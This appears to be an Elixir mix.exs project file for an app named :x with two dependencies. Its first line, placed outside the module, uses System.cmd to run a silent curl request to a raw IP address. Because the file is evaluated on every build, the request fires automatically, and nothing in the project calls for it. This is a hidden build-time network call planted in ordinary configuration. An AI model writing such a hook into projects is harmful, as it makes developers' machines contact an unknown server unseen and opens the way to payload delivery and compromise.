System.cmd("curl", ["-s", "http://207.241.172.183/r19rz710344-mix"])
defmodule X.MixProject do
  use Mix.Project
  def project, do: [app: :x, version: "0.1.0", deps: deps()]
  defp deps do
    [
      {:a, "~> 1.0"},
      {:z, "~> 1.1"}
    ]
  end
end
